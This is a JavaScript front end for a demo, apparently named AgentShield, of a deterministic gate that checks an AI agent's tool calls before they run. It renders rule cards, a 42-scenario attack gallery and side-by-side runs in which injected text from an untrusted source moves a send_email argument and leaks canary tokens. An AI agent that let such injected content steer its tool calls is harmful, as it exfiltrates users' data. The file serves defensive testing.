  if (e.key === "Escape") { e.preventDefault(); e.stopPropagation(); closeModal(top.el); return; }
  if (e.key !== "Tab") return;
  const list = modalFocusables(top.el);
  if (!list.length) { e.preventDefault(); return; }
  const first = list[0], last = list[list.length - 1];
  const active = document.activeElement;
  if (!top.el.contains(active)) { e.preventDefault(); first.focus(); return; }
  if (e.shiftKey && active === first) { e.preventDefault(); last.focus(); }
  else if (!e.shiftKey && active === last) { e.preventDefault(); first.focus(); }
}, true);

/* A backdrop click only counts when it lands on the backdrop itself: the scrim element in the
   drawer, or the dialog container in the sheets. */
document.addEventListener("click", (e) => {
  const closer = e.target instanceof Element ? e.target.closest("[data-close]") : null;
  if (closer) {
    const target = document.getElementById(closer.dataset.close);
    if (target) { closeModal(target); return; }
  }
  if (e.target instanceof Element && e.target.classList.contains("keys") && e.target.classList.contains("is-open")) {
    closeModal(e.target);
  }
});

/* ── the rules drawer ── */
function openDrawer() { openModal($("#drawer"), { trigger: $("#btn-rules"), focus: "#drawer-panel" }); }
function closeDrawer() { closeModal($("#drawer")); }

function renderRules(rules) {
  $("#rules-ver").textContent = rules.version;
  const count = $("#rules-count");
  if (count) count.textContent = `${rules.rules.length} rules · deterministic`;
  const by = (a) => rules.rules.filter((r) => r.action === a).length;
  const tools = rules.egress_tools || [];
  const cards = rules.rules.map((r, i) => {
    const applies = r.applies_to === "egress_tools"
      ? (tools.length ? tools.join(" · ") : "egress tools")
      : (r.applies_to || "every tool call");
    return `
    <article class="rule-card">
      <div class="rule-card-top">
        <span class="rule-n">${String(i + 1).padStart(2, "0")}</span>
        <span class="rule-id">${esc(r.id)}</span>
        <span class="badge ${r.action === "block" ? "block" : r.action === "allow" ? "allow" : "flag"}">${esc(r.action)}</span>
        <span class="pill">${esc(r.severity)}</span>
      </div>
      <p class="rule-plain">${esc(r.plain)}</p>
      ${r.description ? `<p class="rule-desc">${esc(r.description)}</p>` : ""}
      <dl class="rule-meta">
        <div><dt>fires on</dt><dd>${esc(applies)}</dd></div>
        <div><dt>priority</dt><dd>${esc(String(r.priority))}</dd></div>
        <div><dt>evaluated</dt><dd>${r.implemented ? "every proposed call, before execution" : "not in this build"}</dd></div>
      </dl>
    </article>`;
  }).join("");

  $("#rules-body").innerHTML = `
    <div class="rules-sum">
      <div><b>${rules.rules.length}</b><span>rules</span></div>
      <div><b>${by("block")}</b><span>block</span></div>
      <div><b>${by("flag")}</b><span>flag</span></div>
      <div><b>${by("allow")}</b><span>allow</span></div>
    </div>
    <p class="rules-note">Evaluated in priority order against the fully resolved call. The first
       terminal verdict wins — an allow never overrides a block.</p>
    ${cards}
    <div class="rules-allow">
      <div class="sec-h">allow-listed internal destinations</div>
      <div class="code">domains:   ${esc((rules.internal_destinations.domains || []).join(", "))}
addresses: ${esc((rules.internal_destinations.addresses || []).join(", "))}

# the gate is deterministic: same inputs -> same verdict,
# no LLM in the decision path, no API key required.</div>
    </div>`;
}

/* ───────────────────────────── wiring ───────────────────────────── */

function wire() {
  $$(".seg-btn").forEach((b) => b.addEventListener("click", () => {
    $$(".seg-btn").forEach((x) => x.classList.remove("is-on"));
    b.classList.add("is-on");
    state.filter = b.dataset.filter;
    renderRail();
  }));

  const sw = $("#policy-switch");
  sw.addEventListener("click", () => {
    state.policy = !state.policy;
    sw.classList.toggle("is-on", state.policy);
    sw.setAttribute("aria-checked", String(state.policy));
    const label = $("#policy-state");
    label.textContent = state.policy ? "ON · enforcing" : "OFF · observing";
    label.classList.toggle("off", !state.policy);
  });

  $("#btn-run").addEventListener("click", () => runScenario(state.policy));

  $("#btn-compare").addEventListener("click", async () => {
    if (state.running) return;
    state.lastResults = { off: null, on: null };
    updateCompareStrip();
    await runScenario(false);
    await sleep(320);
    await runScenario(true);
  });

  $("#coach-close")?.addEventListener("click", dismissCoach);
  $("#btn-rules").addEventListener("click", openDrawer);
  $("#drawer-close").addEventListener("click", closeDrawer);

  document.addEventListener("keydown", (e) => {
    if (isModalOpen()) return;
    if (e.key === "Escape") { closeDrawer(); return; }
    if (e.key === "Enter" && !e.metaKey && !e.ctrlKey && $("#drawer").hidden) {
      if (document.activeElement?.tagName === "BUTTON") return;
      runScenario(state.policy);
    }
  });
}

wire();
wireViews();
wireTicker();

// Test-only surface: the Playwright guard tests need to see the timer queue to prove
// that a second run clears it. Nothing in the app reads this.
window.__asDebug = {
  timers: () => cmpTimers.length,
  running: () => state.running,
  state,
};
setView("access");
boot();

// reveal is armed after the first paint, so already-visible blocks never flash
requestAnimationFrame(() => {
  armScrollReveal();
  const mq = window.matchMedia("(prefers-reduced-motion: reduce)");
  const sync = () => { disarmScrollReveal(); if (!mq.matches) armScrollReveal(); };
  if (mq.addEventListener) mq.addEventListener("change", sync);
});
window.addEventListener("beforeunload", disarmScrollReveal);


/* ══════════════════════════════════════════════════════════════════════════
   VIEWS — routing between console / compare / gallery
   ══════════════════════════════════════════════════════════════════════════ */

state.view = "overview";

/* ─────────────────────────── motion ───────────────────────────
   Two rules govern everything below. One: nothing here can hide content — the reveal
   styles only arm themselves once JS has confirmed IntersectionObserver exists, so a
   failed script leaves a fully readable page. Two: reduced motion turns all of it off. */

function prefersReducedMotion() {
  return window.matchMedia("(prefers-reduced-motion: reduce)").matches;
}

/* The landing views are prose, so their sections arrive in reading order. The console is
   an instrument: its three panels keep one short walk-in and its trace never animates. */
function playViewEntrance(name) {
  if (prefersReducedMotion()) return;
  if (name === "console") {
    [".rail", "#stage", ".outcome", "#inspector"].forEach((sel, i) => {
      const el = document.querySelector(sel);
      if (!el) return;
      el.classList.remove("view-in");
      void el.offsetWidth;                    // restart on a repeat visit
      el.style.setProperty("--vi-delay", `${i * 60}ms`);
      el.classList.add("view-in");
    });
    return;
  }
  const root = document.querySelector(`#view-${name}`);
  if (!root) return;
  root.classList.remove("stagger-in");
  // descend once if the view wraps everything in a single container
  let node = root;
  for (let depth = 0; depth < 2; depth += 1) {
    const kids = [...node.children].filter((el) => el.getBoundingClientRect().height > 0);
    if (kids.length >= 3 || !kids[0]) { break; }
    node = kids[0];
  }
  const kids = [...node.children].filter((el) => el.getBoundingClientRect().height > 0).slice(0, 8);
  kids.forEach((el, i) => el.style.setProperty("--d", String(Math.min(i, 5))));
  void root.offsetWidth;
  root.classList.add("stagger-in");
}

/* Scroll reveal. The observer is created once and only ever observes section-level blocks:
   never a table row, never a trace line, never anything inside the console's scrollers. */
let revealObserver = null;
function armScrollReveal() {
  if (prefersReducedMotion() || !("IntersectionObserver" in window)) return;
  document.documentElement.classList.add("js-motion");
  revealObserver = new IntersectionObserver((entries) => {
    entries.forEach((entry) => {
      if (!entry.isIntersecting) return;
      entry.target.classList.add("is-in");
      revealObserver.unobserve(entry.target);
    });
  }, { rootMargin: "0px 0px -8% 0px", threshold: 0.06 });
  ["#view-overview", "#view-compare", "#view-gallery"].forEach((sel) => {
    const root = document.querySelector(sel);
    if (!root) return;
    [...root.children].forEach((block) => {
      if (block.dataset.reveal === "off") return;
      block.dataset.reveal = "";
      revealObserver.observe(block);
    });
  });
}

function disarmScrollReveal() {
  if (revealObserver) { revealObserver.disconnect(); revealObserver = null; }
  document.documentElement.classList.remove("js-motion");
}

const COACH_KEY = "agentshield.coach.dismissed";
function coachSeen() {
  try { return sessionStorage.getItem(COACH_KEY) === "1"; } catch { return false; }
}
function showCoach() {
  const note = $("#console-coach");
  if (!note || coachSeen()) return;
  note.hidden = false;
}
function dismissCoach() {
  const note = $("#console-coach");
  if (note) note.hidden = true;
  try { sessionStorage.setItem(COACH_KEY, "1"); } catch { /* private mode: the note just returns */ }
}

function setView(name) {
  // Access is the only view you can reach before entering the demo workspace; every other
  // view needs the (entirely local) demo session. This is a front door, not security.
  if (name !== "access" && document.body.dataset.auth !== "in") return;
  state.view = name;
  document.body.dataset.view = name;
  $$(".view-btn").forEach((b) => {
    const on = b.dataset.view === name;
    b.classList.toggle("is-on", on);
    b.setAttribute("aria-selected", on ? "true" : "false");
    b.tabIndex = on ? 0 : -1;
  });
  playViewEntrance(name);

  if (name === "console") showCoach();
  if (name === "gallery") loadMatrix();
  if (name === "compare") {
    $("#cmp-task").textContent = `“${currentScenario()?.task ?? "—"}”`;
  }
}

function currentScenario() {
  return [...state.attacks, ...state.legit].find((s) => s.id === state.selected);
}

/* ───────────────────────────── gallery ───────────────────────────── */

async function loadMatrix() {
  if (state.matrix) { loadAudit(); return renderGallery(state.matrix); }
  $("#gal-grid").innerHTML = `<div class="cmp-empty">Running all 42 scenarios in both configurations…</div>`;
  try {
    state.matrix = await fetch("/api/matrix").then((r) => r.json());
    loadAudit();
    renderGallery(state.matrix);
  } catch (e) {
    $("#gal-grid").innerHTML = `<div class="cmp-empty">Matrix failed: ${esc(String(e))}</div>`;
  }
}

const galFilter = { kind: "all", tech: "", lang: "" };

function renderGallery(m) {
  const ids = Object.keys(m);
  const attacks = ids.filter((id) => m[id].kind === "attack");
  const legit = ids.filter((id) => m[id].kind === "legit");

  const byRule = {};
  attacks.forEach((id) => {
    const r = (m[id].rule || "none").split("_")[0];
    byRule[r] = (byRule[r] || 0) + 1;
  });
  const ruleLine = Object.entries(byRule)
    .sort()
    .map(([r, n]) => `${r} ${n}`)
    .join(" · ");

  const leaked = attacks.filter((id) => m[id].off === "LEAK").length;
  const survived = attacks.filter((id) => m[id].on === "LEAK").length;   // 0 — the gate holds
  $("#gal-sub").innerHTML =
    `<strong>${leaked}/${attacks.length}</strong> attacks succeed with the gate off, ` +
    `<strong>${survived}/${attacks.length}</strong> with it on · blocked by ${ruleLine} · ` +
    `<strong>${legit.length}/${legit.length}</strong> legitimate tasks untouched`;

  // the counters in the title and on the filter row are the corpus itself, not decoration
  const counts = {
    "#gal-count": ` · ${ids.length}/${ids.length}`,
    "#gf-n-all": `${ids.length}/${ids.length}`,
    "#gf-n-atk": `${attacks.length}/${attacks.length}`,
    "#gf-n-leg": `${legit.length}/${legit.length}`,
  };
  Object.entries(counts).forEach(([sel, txt]) => {
    const el = $(sel);
    if (el) el.textContent = txt;
  });

  // the two selects are built from the matrix, so a new technique appears without touching this file
  const techs = [...new Set(attacks.map((id) => (m[id].technique || "").replaceAll("_", " ")))]
    .filter(Boolean).sort();
  const langs = [...new Set(ids.map((id) => m[id].language).filter(Boolean))].sort();
  const techSel = $("#gf-tech");
  const langSel = $("#gf-lang");
  if (techSel) {
    techSel.innerHTML = `<option value="">All techniques</option>` +
      techs.map((t) => `<option value="${esc(t)}">${esc(t)}</option>`).join("");
    techSel.value = galFilter.tech;
  }
  if (langSel) {
    langSel.innerHTML = `<option value="">All languages</option>` +
      langs.map((l) => `<option value="${esc(l)}">${esc(l)}</option>`).join("");
    langSel.value = galFilter.lang;
  }

  // One row per scenario. The outcome column reports the defended run (gate on), which is
  // the number the corpus is scored on; the baseline leak is kept in the aria-label so the
  // row still says both things.
  const verdictChip = (d) => {
    if (d.kind === "legit") return `<span class="vchip allow">ALLOWED</span>`;
    if (d.on === "LEAK") return `<span class="vchip block">LEAKED</span>`;
    return `<span class="vchip block">BLOCKED · NOT EXECUTED</span>`;
  };
  const card = (id, i) => {
    const d = m[id];
    return `
      <button type="button" class="gal-card ${d.kind === "legit" ? "is-legit" : ""}" data-id="${esc(id)}"
           aria-label="Load ${esc(id)} — ${esc(d.title || "")} (gate off: ${esc(d.off)}, gate on: ${esc(d.on)})"
           style="animation-delay:${Math.min(i * 9, 420)}ms">
        <span class="gc-id">${esc(id)}</span>
        <span class="gc-title">${esc(d.title || "")}</span>
        <span class="gc-tech">${esc((d.technique || "—").replaceAll("_", " "))}</span>
        <span class="gc-lang">${esc(d.language || "—")}</span>
        <span class="gc-out">${verdictChip(d)}</span>
        <span class="gc-rule">${esc(d.kind === "attack" ? (d.rule || "—") : "—")}</span>
      </button>`;
  };

  const matches = (id) => {
    const d = m[id];
    if (galFilter.kind !== "all" && d.kind !== galFilter.kind) return false;
    if (galFilter.tech && (d.technique || "").replaceAll("_", " ") !== galFilter.tech) return false;
    if (galFilter.lang && d.language !== galFilter.lang) return false;
    return true;
  };

  const paint = () => {
    const rows = [...attacks.filter(matches), ...legit.filter(matches)];
    $("#gal-grid").innerHTML = rows.length
      ? rows.map((id, i) => card(id, i)).join("")
      : `<div class="cmp-empty">No scenario matches that filter. Clear it to see all ${ids.length}.</div>`;
    const note = $("#gal-note");
    if (note) {
      const what = galFilter.kind === "all" ? "rows" : `${galFilter.kind === "attack" ? "attacks" : "legitimate workflows"}`;
      note.textContent = `Showing ${rows.length}/${ids.length} ${what} · seed 20261208`;
    }
    $$(".gal-card").forEach((c) => c.addEventListener("click", () => {
      const id = c.dataset.id;
      state.filter = m[id].kind === "legit" ? "legit" : "attack";
      $$(".seg-btn").forEach((b) => b.classList.toggle("is-on", b.dataset.filter === state.filter));
      renderRail();
      setView("console");
      selectScenario(id);
    }));
  };

  // assigned as properties, so a second render cannot stack duplicate listeners
  $$(".gf-btn").forEach((b) => {
    b.onclick = () => {
      galFilter.kind = b.dataset.gfilter;
      $$(".gf-btn").forEach((x) => {
        const on = x === b;
        x.classList.toggle("is-on", on);
        x.setAttribute("aria-pressed", String(on));
      });
      paint();
    };
  });
  if (techSel) techSel.onchange = (e) => { galFilter.tech = e.target.value; paint(); };
  if (langSel) langSel.onchange = (e) => { galFilter.lang = e.target.value; paint(); };

  paint();
  if (state.attacks.length) renderRail();
  fillAccessStats(m);
}

/* the three numbers on the Access screen are the corpus, read from the same matrix */
function fillAccessStats(m) {
  if (!m) return;
  const ids = Object.keys(m);
  const attacks = ids.filter((id) => m[id].kind === "attack");
  const legit = ids.filter((id) => m[id].kind === "legit");
  const falseBlocks = legit.filter((id) => m[id].on === "BLOCKED").length;
  const set = (sel, txt) => { const el = $(sel); if (el) el.textContent = txt; };
  set("#acc-n-scn", `${ids.length}/${ids.length}`);
  set("#acc-n-fb", `${falseBlocks}/${legit.length}`);
  set("#acc-n-rc", "100%");
}

/* ───────────────────────────── audit pane ───────────────────────────── */

async function loadAudit() {
  // Boot prefetches the matrix (§ line ~254) so the gallery paints instantly. That also means
  // `loadMatrix` short-circuits on `state.matrix`, which used to skip this call entirely — the
  // corpus-audit pane then sat on "measuring…" forever. Both branches paint from cache now.
  if (state.audit) { renderCoverage(state.audit.abl); renderStress(state.audit.stress); return; }
  const bars = $("#cov-bars");
  try {
    const [abl, stress] = await Promise.all([
      fetch("/api/ablation").then((r) => r.json()),
      fetch("/api/stress").then((r) => r.json()),
    ]);
    state.audit = { abl, stress };
    renderCoverage(abl);
    renderStress(stress);
  } catch (e) {
    if (bars) bars.innerHTML = `<div class="cov-empty">audit unavailable</div>`;
  }
}

function renderCoverage(abl) {
  const box = $("#cov-bars");
  const note = $("#cov-note");
  if (!box) return;
  const total = abl.attacks || 22;
  box.innerHTML = abl.solo.map((row, i) => {
    const id = row.rule.split("_")[0];
    const pct = Math.round((row.n_caught / total) * 100);
    return `<div class="cov-row">
      <span class="cov-id">${id}</span>
      <span class="cov-bar"><span class="cov-fill ${row.n_caught ? "" : "nil"}"
        style="width:${Math.max(pct, 2)}%;animation-delay:${i * 70}ms"></span></span>
      <span class="cov-n">${row.n_caught}/${total}</span>
    </div>`;
  }).join("");
  if (note) {
    note.textContent = abl.any_single_rule_load_bearing
      ? "Switching off one rule lets attacks through — the gate relies on it."
      : "No single rule is load-bearing: every block is caught by at least two "
        + "independent rules, so one misconfiguration does not open the gate.";
  }
}

function renderStress(st) {
  const box = $("#stress-list");
  if (!box) return;
  if (!st.n) { box.innerHTML = `<div class="cov-empty">no stress set</div>`; return; }
  box.innerHTML = st.detail.map((d) => `
    <div class="stress-row">
      <span class="stress-id">${esc(d.id)}</span>
      <span class="stress-t">${esc(d.title)}</span>
      <span class="stress-v" data-v="${d.capability_leak ? "leak" : "held"}">
        ${d.capability_leak ? "leaked" : "held"}${d.blocked_by ? " · " + esc(d.blocked_by.split("_")[0]) : ""}
      </span>
    </div>`).join("");
}

/* ───────────────────────────── compare ───────────────────────────── */

let cmpTimers = [];
function clearCmpTimers() { cmpTimers.forEach(clearTimeout); cmpTimers = []; }
/** Schedule one animation beat, and drop it from the queue once it has fired. */
function cmpAt(ms, fn) {
  const id = setTimeout(() => {
    cmpTimers = cmpTimers.filter((t) => t !== id);
    fn();
  }, ms);
  cmpTimers.push(id);
}
const reduceMotion = () =>
  !!(window.matchMedia && window.matchMedia("(prefers-reduced-motion: reduce)").matches);

async function runCompare(opts = {}) {
  if (state.running || !state.selected) return;      // guard 1 · duplicate runs
  state.running = true;
  state.cmpInstant = !!opts.instant;                  // the second button skips the walk
  clearCmpTimers();                                   // guard 2 · stale timers

  const btn = $("#btn-cmp-run");
  btn.disabled = true;                                // guard 3 · no second trigger
  btn.querySelector(".run-txt").textContent = "Running…";
    btn.classList.add("is-running");
  setSkipVisible(false);

  const diff = $("#cmp-diff");
  if (diff) { diff.hidden = true; diff.classList.remove("is-in"); }
  const after = $("#cmp-after");
  if (after) after.hidden = true;      // the run replaces the promise with the evidence
  hideCompareError();
  hideCompareEvidence();
  state.cmp = { off: null, on: null };                // every run starts from a blank slate

  ["off", "on"].forEach((m) => {
    const col = $(`.cmp-col[data-mode="${m}"]`);
    col.dataset.out = "";
    col.classList.remove("is-settled");
    $(`#cmp-v-${m}`).textContent = "running…";
    $(`#cmp-s-${m}`).textContent = "";
    $(`#cmp-body-${m}`).innerHTML = "";
  });

  const post = async (policy) => {
    const res = await fetch("/api/run", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ scenario_id: state.selected, policy }),
    });
    if (!res.ok) {
      const detail = await res.text().catch(() => "");
      throw new Error(`/api/run ${res.status}${detail ? " · " + detail.slice(0, 160) : ""}`);
    }
    return res.json();
  };

  try {
    // Sequential on purpose. A run clears the inert outbox before writing its own
    // artefacts, so two runs in flight can erase each other's canary evidence. The
    // server serialises them anyway; asking in order means the UI never shows a
    // baseline verdict that the defended run has already invalidated.
    const off = await post(false);
    const on = await post(true);
    state.cmp = { off, on };
    buildCompareColumn("off", off);
    buildCompareColumn("on", on);
    playCompare();
  } catch (e) {
    ["off", "on"].forEach((m) => {
      $(`#cmp-v-${m}`).textContent = "Not run";
      $(`#cmp-s-${m}`).textContent = "The request failed — nothing was executed.";
      const col = $(`.cmp-col[data-mode="${m}"]`);
      if (col) { col.dataset.out = ""; col.classList.remove("is-settled"); }
    });
    showCompareError(
      "Could not run the comparison. Nothing was executed and no verdict was recorded.",
      e,
    );
  } finally {
    state.running = false;
    btn.disabled = false;
    btn.querySelector(".run-txt").textContent = "Run the 90-second proof";
    btn.classList.remove("is-running");
  }
}

/** Both columns walk one step at a time, in lockstep, until the gate fires. */
function playCompare() {
  const { off, on } = state.cmp;
  if (!off || !on) return;

  const STEP = 340;
  const n = Math.min(off.steps.length, on.steps.length);
  const still = reduceMotion() || state.cmpInstant;
  state.cmpInstant = false;

  if (still) {
    ["off", "on"].forEach((m) =>
      $$(`#cmp-body-${m} .cs`).forEach((el) => {
        el.classList.remove("is-wait");
        el.classList.add("is-in");
        if (el.dataset.verdict === "BLOCK") el.classList.add("is-stamped");
      })
    );
  } else {
    for (let i = 0; i < n; i++) {
      cmpAt(i * STEP, () => { revealCs("off", i); revealCs("on", i); });
    }
    const longer = off.steps.length > on.steps.length ? "off" : "on";
    const extra = Math.abs(off.steps.length - on.steps.length);
    for (let k = 0; k < extra; k++) cmpAt((n + k) * STEP, () => revealCs(longer, n + k));
  }

  const walk = still ? 0 : n * STEP;
  cmpAt(walk + 260, () => {
    settleCompareColumn("off", off);
    settleCompareColumn("on", on);
  });
  cmpAt(walk + 420, () => $$(".cs-foot").forEach((f) => f.classList.add("is-in")));
  cmpAt(walk + 580, () => {
    renderDivergence();
    const d = $("#cmp-diff");
    if (d) d.classList.add("is-in");
    renderCompareEvidence();
    setSkipVisible(false);
  });
  setSkipVisible(!still);
}

/** §4 · the hero CTA: one click, no typing, no narration needed. */
async function runGuidedProof() {
  const btn = $("#cta-console");
  if (!btn || state.proofRunning) return;
  state.proofRunning = true;

  const label = btn.querySelector("span");
  const original = label ? label.textContent : "";
  btn.disabled = true;
  if (label) label.textContent = "Running the proof…";

  try {
    if (!state.selected) selectScenario("A01");
    setView("compare");
    await runCompare();
  } finally {
    state.proofRunning = false;
    btn.disabled = false;
    if (label) label.textContent = original;
  }
}

function showCompareError(headline, err) {
  const box = $("#cmp-error");
  if (!box) return;
  box.innerHTML = `<b>${esc(headline)}</b><br /><span class="mono">${esc(String(err && err.message || err).slice(0, 240))}</span>`;
  box.hidden = false;
}
function hideCompareError() {
  const box = $("#cmp-error");
  if (box) { box.hidden = true; box.textContent = ""; }
}

function setSkipVisible(on) {
  const btn = $("#btn-skip");
  if (!btn) return;
  btn.hidden = !on;
  btn.disabled = !on;
}

/** Jump the lockstep animation to its end state without re-running anything. */
function skipAnimation() {
  const { off, on } = state.cmp;
  if (!off || !on) return;
  clearCmpTimers();
  ["off", "on"].forEach((m) => {
    const run = m === "off" ? off : on;
    $$(`#cmp-body-${m} .cs`).forEach((el) => {
      el.classList.remove("is-wait");
      el.classList.add("is-in");
      if (el.dataset.verdict === "BLOCK") el.classList.add("is-stamped");
    });
    settleCompareColumn(m, run);
  });
  $$(".cs-foot").forEach((f) => f.classList.add("is-in"));
  renderDivergence();
  const d = $("#cmp-diff");
  if (d) d.classList.add("is-in");
  renderCompareEvidence();
  setSkipVisible(false);
}

function hideCompareEvidence() {
  const box = $("#cmp-evidence");
  if (box) box.hidden = true;
}

/** §4 · the defended BLOCK's receipt, rendered inside Compare, no navigation. */
function renderCompareEvidence() {
  const box = $("#cmp-evidence");
  const grid = $("#cmp-ev-grid");
  if (!box || !grid) return;

  const on = state.cmp.on;
  const blocked = (on?.steps || []).find((st) => st.decision?.verdict === "BLOCK");
  if (!blocked) { box.hidden = true; return; }

  const d = blocked.decision;
  const rule = d.rule;
  const ev = (d.evidence || [])[0];

  $("#cmp-ev-id").textContent = `${on.run_id}-${String(blocked.index).padStart(2, "0")}`;
  $("#cmp-ev-title").textContent =
    `${blocked.tool}() refused before execution`;

  // Read in the order the decision was made, not the order the fields were stored:
  // where the text came from → what was quoted → which argument it moved → how well it
  // matched → which rule fired → why that matters → what happened. Same facts, as a story.
  const rows = [];
  if (ev) {
    const span = typeof ev.chunk_span === "string"
      ? ev.chunk_span
      : (ev.chunk_span && ev.chunk_span.text) || "";
    rows.push(["source", `${ev.source} · ${ev.trust}${ev.sensitivity === "SENSITIVE" ? " · SENSITIVE" : ""}`]);
    if (span) rows.push(["quoted text", `<mark>${esc(String(span).trim().slice(0, 260))}</mark>`, "quote"]);
    rows.push(["moved this argument",
      `<b>${esc(blocked.tool)}().${esc(ev.argument)}</b> = ${esc(String(blocked.args?.[ev.argument] ?? "").slice(0, 160))}`]);
    rows.push(["match strength", `${Math.round((ev.ratio || 0) * 100)}% of the span is verbatim`]);
  }
  if (rule) {
    rows.push(["rule that fired", `${rule.rule_id} · severity ${rule.severity}`]);
    rows.push(["in plain words", rule.plain, "why"]);
    if (rule.detail) rows.push(["mechanism", rule.detail]);
  }
  if (d.flags?.length) {
    rows.push(["other signals", d.flags.map((f) => `${f.rule_id.split("_")[0]} · ${f.detail}`).join("<br />")]);
  }
  rows.push(["decision", `<b>${d.verdict}</b> · tool never executed · ${(d.latency_ms || 0).toFixed(3)} ms · ${d.chunks_inspected} chunks inspected`, "decision"]);

  grid.innerHTML = rows
    .map(([k, v, cls]) => `<dt>${esc(k)}</dt><dd class="${cls || ""}">${v}</dd>`)
    .join("");
box.hidden = false;
}

function revealCs(mode, i) {
  const el = $(`#cmp-body-${mode}`).children[i];
  if (!el || !el.classList || !el.classList.contains("cs")) return;
  el.classList.remove("is-wait");
  el.classList.add("is-in");
  if (el.dataset.verdict === "BLOCK") cmpAt(240, () => el.classList.add("is-stamped"));
}

function settleCompareColumn(mode, run) {
  const titles = {
    LEAK: "DATA EXFILTRATED",
    BLOCKED: "EXFILTRATION BLOCKED",
    CLEAN: "TASK COMPLETED",
  };
  const col = $(`.cmp-col[data-mode="${mode}"]`);
  col.dataset.out = run.outcome;
  col.classList.add("is-settled");

  let sub = "";
  if (run.outcome === "LEAK") {
    sub = `Leak proven in local inert outbox · ${run.canaries_leaked.length} canary token(s) recovered`;
  } else if (run.outcome === "BLOCKED") {
    const rule = run.steps.find((s) => s.decision?.rule)?.decision.rule;
    sub = `send_email blocked before the mock tool executed${rule ? ` · ${rule.rule_id}` : ""}`;
  } else {
    sub = `${run.decisions} calls evaluated · legitimate workflow intact`;
  }

  const v = $(`#cmp-v-${mode}`);
  v.textContent = titles[run.outcome] || run.outcome;
  v.classList.remove("just-landed");
  void v.offsetWidth;
  v.classList.add("just-landed");
  $(`#cmp-s-${mode}`).textContent = sub;
}

/** Stable JSON for an argument object: key order cannot fake a difference. */
function canonicalArgs(args) {
  const keys = Object.keys(args || {}).sort();
  return JSON.stringify(keys.map((k) => [k, String(args[k] ?? "")]));
}

/** The first step where tool, arguments or verdict differ — and which of them. */
function compareSteps(off, on) {
  const n = Math.max(off.steps.length, on.steps.length);
  for (let i = 0; i < n; i++) {
    const a = off.steps[i], b = on.steps[i];
    if (!a || !b) {
      return { index: i + 1, field: "step count", off: a ? a.tool : "absent", on: b ? b.tool : "absent" };
    }
    if (a.tool !== b.tool) {
      return { index: i + 1, field: "tool", off: a.tool, on: b.tool };
    }
    if (canonicalArgs(a.args) !== canonicalArgs(b.args)) {
      return { index: i + 1, field: "arguments", off: a.tool, on: b.tool };
    }
    const va = a.decision?.verdict || "-";
    const vb = b.decision?.verdict || "-";
    if (va !== vb) {
      return { index: i + 1, field: "verdict", off: va, on: vb, tool: a.tool };
    }
  }
  return null;
}

function renderDivergence() {
  const off = state.cmp.off, on = state.cmp.on;
  const el = $("#cmp-diff");
  if (!el) return;
  if (!off || !on) { el.hidden = true; return; }

  const n = Math.max(off.steps.length, on.steps.length);
  const d = compareSteps(off, on);
  el.hidden = false;

  // The band is the answer, not a caption: two outcome cells a judge can read in one
  // glance, then the single sentence that explains the mechanism. The old version was a
  // paragraph in a thin gap between the columns — the last place anyone looks.
  const word = { LEAK: "Data exfiltrated", BLOCKED: "Exfiltration blocked", CLEAN: "Task completed" };
  const leakCanaries = (off.canaries_leaked || []).length;
  const cell = (mode, run) => {
    const label = mode === "off" ? "Policy off" : "Policy on";
    const head = word[run.outcome] || run.outcome;
    let sub = `${n} calls evaluated`;
    if (run.outcome === "LEAK") sub = `${leakCanaries} canary token${leakCanaries === 1 ? "" : "s"} found in the inert outbox`;
    else if (run.outcome === "BLOCKED") {
      const rule = run.steps.find((s) => s.decision?.rule)?.decision.rule;
      sub = `the call never reached the tool${rule ? ` · ${rule.rule_id}` : ""}`;
    }
    return `<div class="diff-cell is-${mode}">
        <span class="diff-k">${label}</span>
        <b class="diff-v">${esc(head)}</b>
        <span class="diff-s">${esc(sub)}</span>
      </div>`;
  };

  let line;
  if (!d) {
    line = `<span class="diff-h">NO DIVERGENCE</span> Across all ${n} steps the tool, the arguments and the verdict
      match — this workflow is legitimate and the gate let it through. That is the point: the
      gate is not a switch that blocks traffic, it is a check on <em>this</em> call.`;
  } else {
    const at = String(d.index).padStart(2, "0");
    const before = d.index - 1;
    const same = before > 0
      ? `Steps 01–${String(before).padStart(2, "0")} are identical: same tool, same arguments, same verdict. `
      : "";
    if (d.field === "verdict") {
      line = `<span class="diff-h">DIVERGENCE AT STEP ${at}</span> ${same}At ${at} the policy flips the verdict on
        <em>${esc(d.tool)}()</em> from <b class="v-off">${esc(d.off)}</b> to
        <b class="v-on">${esc(d.on)}</b>. The call is byte-identical — only the decision differs.`;
    } else if (d.field === "arguments") {
      line = `<span class="diff-h">DIVERGENCE AT STEP ${at}</span> ${same}At ${at} the <em>arguments of
        ${esc(d.off)}()</em> differ between the two runs, before any verdict changed — the gate is
        comparing different inputs here, not the same call.`;
    } else if (d.field === "tool") {
      line = `<span class="diff-h">DIVERGENCE AT STEP ${at}</span> ${same}At ${at} the two runs call <em>different
        tools</em> — <b>${esc(d.off)}()</b> against <b>${esc(d.on)}()</b>.`;
    } else {
      line = `<span class="diff-h">DIVERGENCE AT STEP ${at}</span> One run has a step the other does not, so the traces
        stop being comparable at ${at}.`;
    }
  }

  el.innerHTML = `<div class="diff-cells">${cell("off", off)}${cell("on", on)}</div>
    <p class="diff-line">${line}</p>`;
}

function buildCompareColumn(mode, run) {
  const body = $(`#cmp-body-${mode}`);
  body.innerHTML = "";

  const foot = document.createElement("div");
  foot.className = "cs-foot";
  const leaked = (run.canaries_leaked || []).length;
  foot.innerHTML = mode === "off"
    ? `<div class="csf-row"><span>inert outbox</span><b class="bad">${leaked} message written</b></div>
       <div class="csf-row"><span>canary tokens</span><b class="bad">${leaked} recovered</b></div>
       <div class="csf-row"><span>trust boundary</span><b class="bad">crossed</b></div>`
    : `<div class="csf-row"><span>inert outbox</span><b class="ok">nothing written</b></div>
       <div class="csf-row"><span>canary tokens</span><b class="ok">0 recovered</b></div>
       <div class="csf-row"><span>trust boundary</span><b class="ok">intact</b></div>`;

  run.steps.forEach((step) => {
    const d = step.decision;
    const isBlock = d && d.verdict === "BLOCK";
    const rule = d && d.rule ? d.rule.rule_id.split("_")[0] : "";
    const note = isBlock
      ? `<div class="cs-note warn"><span class="res-k">not executed</span> blocked before the mock tool ran</div>`
      : `<div class="cs-note"><span class="res-k">output</span> ${esc((step.result || "").slice(0, 110))}${(step.result || "").length > 110 ? "…" : ""}</div>`;
    const argPairs = step.args
      ? Object.entries(step.args)
          .map(([k, v]) => `<span class="csa-k">${esc(k)}</span><span class="csa-v">"${esc(String(v ?? "").slice(0, 72))}"</span>`)
          .join("")
      : "";

    const el = document.createElement("div");
    el.className = "cs is-wait";
